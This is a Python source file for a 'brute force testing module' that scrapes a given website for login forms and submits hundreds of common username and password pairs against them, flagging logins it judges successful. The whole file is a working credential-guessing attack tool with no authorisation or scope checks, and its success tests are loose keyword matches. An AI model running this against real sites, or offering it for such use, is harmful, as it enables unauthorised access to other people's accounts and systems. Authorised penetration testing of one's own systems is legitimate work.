#!/usr/bin/env python3
"""
Enhanced Brute Force Testing Module
Expert-level authentication testing with comprehensive form detection
"""

import requests
import re
import time
import logging
from bs4 import BeautifulSoup
from urllib.parse import urljoin, urlparse
import random

class BruteForceTester:
    def __init__(self):
        self.session = requests.Session()
        self.session.headers.update({
            'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/91.0.4472.124 Safari/537.36'
        })
        
        # Enhanced credential lists
        self.common_usernames = [
            'admin', 'administrator', 'root', 'user', 'test', 'guest', 'demo',
            'manager', 'operator', 'support', 'helpdesk', 'info', 'webmaster',
            'system', 'service', 'api', 'mobile', 'app', 'web', 'site',
            'login', 'auth', 'user1', 'user2', 'admin1', 'admin2',
            'testuser', 'demo_user', 'guest_user', 'default', 'anonymous',
            'public', 'private', 'internal', 'external', 'dev', 'developer',
            'qa', 'tester', 'monitor', 'backup', 'restore', 'install',
            'setup', 'config', 'maintenance', 'update', 'upgrade', 'patch'
        ]
        
        self.common_passwords = [
            'admin', 'password', '123456', '12345678', 'qwerty', 'abc123',
            'password123', 'admin123', 'root', 'toor', 'secret', 'test',
            'guest', 'demo', 'user', 'pass', 'login', 'welcome', 'hello',
            'changeme', 'default', '1234', '12345', '123456789', 'letmein',
            'monkey', 'dragon', 'master', 'shadow', 'superman', 'batman',
            'trustno1', 'jordan', 'harley', 'ranger', 'iwantu', '2000',
            'black', 'baseball', 'tiger', 'charlie', 'thomas', 'hunter',
            'michelle', 'charles', 'andrew', 'matthew', 'access', 'yankees',
            '987654321', 'dallas', 'austin', 'thunder', 'taylor', 'bailey',
            'qwertyuiop', '121212', 'buster', 'butterfly', 'dragon', 'flower',
            'football', 'green', 'hammer', 'hello', 'hunter', 'jordan',
            'letmein', 'maggie', 'master', 'mike', 'mustang', 'password',
            'pussy', 'qwerty', 'ranger', 'richard', 'robert', 'shadow',
            'steelers', 'steven', 'sunshine', 'superman', 'tiger', 'trustno1',
            'welcome', 'whatever', 'zaq1zaq1', 'zxcvbnm', '111111', '123123',
            '1234567', '1234567890', '123qwe', '1q2w3e4r', '1qaz2wsx',
            '654321', '666666', '777777', '888888', '999999', 'aaaaaa',
            'abc123', 'access', 'admin', 'administrator', 'alex', 'andrew',
            'angela', 'anthony', 'apple', 'ashley', 'austin', 'bailey',
            'baseball', 'basketball', 'batman', 'black', 'buster', 'butterfly',
            'charlie', 'charlie', 'chris', 'dallas', 'daniel', 'david',
            'dragon', 'flower', 'football', 'freedom', 'george', 'green',
            'hammer', 'hello', 'hunter', 'jordan', 'joshua', 'letmein',
            'maggie', 'master', 'mike', 'mustang', 'password', 'pussy',
            'qwerty', 'ranger', 'richard', 'robert', 'shadow', 'steelers',
            'steven', 'sunshine', 'superman', 'tiger', 'trustno1', 'welcome',
            'whatever', 'zaq1zaq1', 'zxcvbnm'
        ]
        
        # Advanced form detection patterns
        self.form_patterns = {
            'login': [
                r'login', r'signin', r'sign_in', r'auth', r'authenticate',
                r'user', r'username', r'email', r'password', r'passwd',
                r'submit', r'enter', r'access', r'portal', r'admin',
                r'logon', r'log_in', r'user_login', r'admin_login'
            ],
            'registration': [
                r'register', r'signup', r'sign_up', r'create', r'new',
                r'account', r'join', r'enroll', r'subscribe', r'signup',
                r'registration', r'create_account', r'new_user'
            ],
            'password_reset': [
                r'reset', r'forgot', r'recover', r'change', r'update',
                r'password_reset', r'forgot_password', r'recover_password',
                r'change_password', r'update_password'
            ]
        }
        
        # Enhanced success indicators
        self.success_indicators = [
            r'welcome', r'dashboard', r'profile', r'account', r'logout',
            r'success', r'logged in', r'authenticated', r'authorized',
            r'admin panel', r'control panel', r'management', r'home',
            r'my account', r'user panel', r'admin area', r'secure area'
        ]
        
        self.failure_indicators = [
            r'invalid', r'incorrect', r'wrong', r'failed', r'error',
            r'not found', r'denied', r'rejected', r'blocked', r'locked',
            r'timeout', r'expired', r'disabled', r'suspended', r'banned'
        ]
    
    def detect_login_forms(self, target_url):
        """Enhanced login form detection"""
        try:
            logging.info(f"Detecting login forms on {target_url}")
            
            # Clean URL
            clean_url = target_url.strip()
            if not clean_url.startswith(('http://', 'https://')):
                clean_url = 'https://' + clean_url
            
            response = self.session.get(clean_url, timeout=15, allow_redirects=True)
            response.raise_for_status()
            
            soup = BeautifulSoup(response.text, 'html.parser')
            forms = soup.find_all('form')
            
            login_forms = []
            
            for form in forms:
                form_info = self.analyze_form(form, clean_url)
                if form_info['is_login_form']:
                    login_forms.append(form_info)
                    logging.info(f"Found login form: {form_info['action']}")
            
            logging.info(f"Found {len(login_forms)} login forms on {target_url}")
            return login_forms
            
        except Exception as e:
            logging.error(f"Error detecting login forms: {e}")
            return []
    
    def analyze_form(self, form, base_url):
        """Analyze form to determine if it's a login form"""
        form_info = {
            'action': form.get('action', ''),
            'method': form.get('method', 'get').upper(),
            'inputs': [],
            'is_login_form': False,
            'username_field': None,
            'password_field': None,
            'submit_field': None
        }
        
        # Get form action URL
        if form_info['action'].startswith('http'):
            form_info['action'] = form_info['action']
        else:
            form_info['action'] = urljoin(base_url, form_info['action'])
        
        # Analyze form inputs
        inputs = form.find_all(['input', 'textarea', 'select'])
        username_fields = []
        password_fields = []
        
        for input_field in inputs:
            input_name = input_field.get('name', '').lower()
            input_type = input_field.get('type', 'text').lower()
            input_id = input_field.get('id', '').lower()
            input_class = ' '.join(input_field.get('class', [])).lower()
            
            input_info = {
                'name': input_field.get('name', ''),
                'type': input_type,
                'id': input_id,
                'class': input_class,
                'placeholder': input_field.get('placeholder', ''),
                'value': input_field.get('value', '')
            }
            
            form_info['inputs'].append(input_info)
            
            # Detect username fields
            if any(pattern in input_name for pattern in ['user', 'login', 'email', 'account']):
                username_fields.append(input_info)
            elif any(pattern in input_id for pattern in ['user', 'login', 'email', 'account']):
                username_fields.append(input_info)
            elif any(pattern in input_class for pattern in ['user', 'login', 'email', 'account']):
                username_fields.append(input_info)
            
            # Detect password fields
            if input_type == 'password':
                password_fields.append(input_info)
            elif 'pass' in input_name:
                password_fields.append(input_info)
            elif 'pass' in input_id:
                password_fields.append(input_info)
            
            # Detect submit buttons
            if input_type in ['submit', 'button']:
                form_info['submit_field'] = input_info
        
        # Determine if this is a login form
        has_username = len(username_fields) > 0
        has_password = len(password_fields) > 0
        has_submit = form_info['submit_field'] is not None
        
        # Additional checks
        form_text = form.get_text().lower()
        form_action = form_info['action'].lower()
        
        login_indicators = 0
        for pattern in self.form_patterns['login']:
            if re.search(pattern, form_text) or re.search(pattern, form_action):
                login_indicators += 1
        
        # Determine if it's a login form
        if (has_username and has_password) or login_indicators >= 2:
            form_info['is_login_form'] = True
            form_info['username_field'] = username_fields[0] if username_fields else None
            form_info['password_field'] = password_fields[0] if password_fields else None
        
        return form_info
    
    def test_credentials(self, form_info, max_attempts=50):
        """Test credentials against a login form"""
        results = {
            'form_action': form_info['action'],
            'method': form_info['method'],
            'attempts_made': 0,
            'successful_logins': [],
            'failed_attempts': 0,
            'blocked': False,
            'timeout': False
        }
        
        if not form_info['is_login_form']:
            logging.warning("Form is not identified as a login form")
            return results
        
        # Prepare test credentials
        test_credentials = []
        
        # Add common username/password combinations
        for username in self.common_usernames[:20]:  # Limit to first 20 usernames
            for password in self.common_passwords[:20]:  # Limit to first 20 passwords
                test_credentials.append((username, password))
        
        # Add some specific combinations
        specific_combinations = [
            ('admin', 'admin'), ('admin', 'password'), ('admin', '123456'),
            ('root', 'root'), ('root', 'toor'), ('root', 'password'),
            ('user', 'user'), ('user', 'password'), ('test', 'test'),
            ('demo', 'demo'), ('guest', 'guest'), ('anonymous', 'anonymous'),
            ('administrator', 'administrator'), ('admin', 'admin123'),
            ('admin', 'password123'), ('admin', 'admin1234'),
            ('root', 'password'), ('root', '123456'), ('root', 'admin'),
            ('user', '123456'), ('test', 'password'), ('demo', '123456')
        ]
        
        test_credentials.extend(specific_combinations)
        
        # Remove duplicates
        test_credentials = list(set(test_credentials))
        
        logging.info(f"Testing {len(test_credentials)} credential combinations")
        
        for i, (username, password) in enumerate(test_credentials):
            if results['attempts_made'] >= max_attempts:
                break
            
            try:
                # Prepare form data
                form_data = {}
                
                # Add username field
                if form_info['username_field']:
                    form_data[form_info['username_field']['name']] = username
                
                # Add password field
                if form_info['password_field']:
                    form_data[form_info['password_field']['name']] = password
                
                # Add other required fields
                for input_field in form_info['inputs']:
                    if input_field['name'] and input_field['name'] not in form_data:
                        if input_field['type'] in ['hidden', 'text']:
                            form_data[input_field['name']] = input_field.get('value', '')
                
                # Submit form
                if form_info['method'] == 'POST':
                    response = self.session.post(form_info['action'], data=form_data, timeout=10)
                else:
                    response = self.session.get(form_info['action'], params=form_data, timeout=10)
                
                results['attempts_made'] += 1
                
                # Analyze response
                response_text = response.text.lower()
                response_length = len(response.text)
                
                # Check for success indicators
                success_found = any(re.search(pattern, response_text) for pattern in self.success_indicators)
                failure_found = any(re.search(pattern, response_text) for pattern in self.failure_indicators)
                
                # Additional success checks
                if response.status_code == 200 and not failure_found:
                    # Check for redirect to dashboard or profile
                    if 'dashboard' in response_text or 'profile' in response_text or 'welcome' in response_text:
                        success_found = True
                    
                    # Check for session cookies or tokens
                    if 'session' in response.headers.get('Set-Cookie', '').lower():
                        success_found = True
                    
                    # Check for authentication tokens
                    if 'token' in response_text or 'auth' in response_text:
                        success_found = True
                
                if success_found:
                    login_result = {
                        'username': username,
                        'password': password,
                        'response_code': response.status_code,
                        'response_length': response_length,
                        'confidence': 0.9,
                        'indicators': 'Success indicators found in response'
                    }
                    results['successful_logins'].append(login_result)
                    logging.info(f"Successful login found: {username}:{password}")
                else:
                    results['failed_attempts'] += 1
                
                # Check for blocking
                if response.status_code == 429 or 'blocked' in response_text or 'locked' in response_text:
                    results['blocked'] = True
                    logging.warning("Account appears to be blocked/locked")
                    break
                
                # Rate limiting
                time.sleep(0.5)  # Small delay between attempts
                
            except Exception as e:
                logging.debug(f"Error testing credentials {username}:{password}: {e}")
                results['failed_attempts'] += 1
                continue
        
        # Calculate success rate
        total_attempts = results['attempts_made']
        if total_attempts > 0:
            success_rate = (len(results['successful_logins']) / total_attempts) * 100
            results['success_rate'] = f"{success_rate:.2f}%"
        else:
            results['success_rate'] = "0.00%"
        
        logging.info(f"Brute force completed: {len(results['successful_logins'])} successful logins out of {total_attempts} attempts")
        return results
    
    def run_brute_force_scan(self, target_url):
        """Run comprehensive brute force scan"""
        try:
            logging.info(f"Starting brute force scan for {target_url}")
            
            # Detect login forms
            login_forms = self.detect_login_forms(target_url)
            
            if not login_forms:
                logging.warning("No login forms detected")
                return {
                    'total_forms_tested': 0,
                    'successful_logins': [],
                    'failed_attempts': 0,
                    'success_rate': '0.00%',
                    'forms_analyzed': []
                }
            
            # Test each login form
            all_results = []
            total_successful = 0
            total_failed = 0
            
            for form_info in login_forms:
                logging.info(f"Testing login form: {form_info['action']}")
                results = self.test_credentials(form_info)
                all_results.append(results)
                
                total_successful += len(results['successful_logins'])
                total_failed += results['failed_attempts']
            
            # Compile final results
            final_results = {
                'total_forms_tested': len(login_forms),
                'successful_logins': [],
                'failed_attempts': total_failed,
                'success_rate': '0.00%',
                'forms_analyzed': all_results
            }
            
            # Collect all successful logins
            for result in all_results:
                final_results['successful_logins'].extend(result['successful_logins'])
            
            # Calculate overall success rate
            total_attempts = sum(result['attempts_made'] for result in all_results)
            if total_attempts > 0:
                success_rate = (total_successful / total_attempts) * 100
                final_results['success_rate'] = f"{success_rate:.2f}%"
            
            logging.info(f"Brute force scan completed: {final_results}")
            return final_results
            
        except Exception as e:
            logging.error(f"Error during brute force scan: {e}")
            return {
                'error': str(e),
                'total_forms_tested': 0,
                'successful_logins': [],
                'failed_attempts': 0,
                'success_rate': '0.00%'
            } 